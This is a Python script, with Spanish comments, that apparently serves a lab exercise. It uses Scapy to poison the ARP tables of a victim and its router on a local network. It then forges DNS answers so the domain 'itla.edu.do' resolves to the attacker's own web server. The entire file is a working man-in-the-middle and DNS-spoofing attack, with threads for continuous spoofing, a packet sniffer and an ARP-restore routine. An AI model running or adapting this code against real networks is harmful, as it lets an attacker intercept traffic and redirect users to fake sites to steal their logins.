# dns_spoof_itla.py
from scapy.all import *
import threading
import time

# --- CONFIGURACIÓN ---
# IP de la víctima
target_ip = "192.168.10.23" 
# IP de la puerta de enlace (router)
gateway_ip = "192.168.10.1"
# Dominio a spoofear
domain_to_spoof = "itla.edu.do"
# IP a la que se redirigirá el dominio (tu servidor web local)
redirect_ip = "192.168.10.22" # ¡CAMBIA ESTO POR TU IP LOCAL!
# --------------------

# Paquetes ARP para engañar a la víctima y al router
target_mac = getmacbyip(target_ip)
gateway_mac = getmacbyip(gateway_ip)

def restore_arp():
    """Restaura las ablas ARP a su estado original para dejar todo como estaba."""
    print("[*] Restaurando tablas ARP...")
    send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip), count=5, verbose=False)
    send(ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip), count=5, verbose=False)
    print("[+] Tablas ARP restauradas. Ataque finalizado.")
    os.kill(os.getpid(), signal.SIGINT)

def arp_spoof():
    """Realiza el ARP Spoofing continuamente."""
    print(f"[*] Iniciando ARP Spoofing. Engañando a {target_ip} para que piense que {gateway_ip} soy yo.")
    try:
        while True:
            # Enviar paquete ARP a la víctima diciendo que somos el router
            send(ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip), verbose=False)
            # Enviar paquete ARP al router diciendo que somos la víctima
            send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip), verbose=False)
            time.sleep(2)
    except KeyboardInterrupt:
        restore_arp()

def dns_spoof(pkt):
    """Intercepta y modifica las respuestas DNS."""
    if pkt.haslayer(DNSQR) and pkt[DNS].qd.qname.decode() == domain_to_spoof + '.':
        print(f"[+] Petición DNS detectada para {domain_to_spoof}. Enviando respuesta falsa a {redirect_ip}.")
        
        # Construir la respuesta DNS falsa
        spoofed_pkt = IP(dst=pkt[IP].src, src=pkt[IP].dst) / \
                      UDP(dport=pkt[UDP].sport, sport=pkt[UDP].dport) / \
                      DNS(id=pkt[DNS].id, qr=1, qd=pkt[DNS].qd,
                          an=DNSRR(rrname=pkt[DNS].qd.qname, rdata=redirect_ip))
        
        send(spoofed_pkt, verbose=False)
        # Opcional: descartar el paquete original para evitar que llegue la respuesta real
        # return "DROP"

# --- INICIO DEL ATAQUE ---
if __name__ == "__main__":
    # Iniciar el hilo para el ARP Spoofing
    arp_thread = threading.Thread(target=arp_spoof, daemon=True)
    arp_thread.start()
    
    print("[*] Iniciando sniffer de DNS. Presiona CTRL+C para detener.")
    try:
        # Filtro para capturar solo tráfico UDP en el puerto 53 (DNS)
        sniff(filter="udp port 53", prn=dns_spoof, store=0)
    except KeyboardInterrupt:
        restore_arp()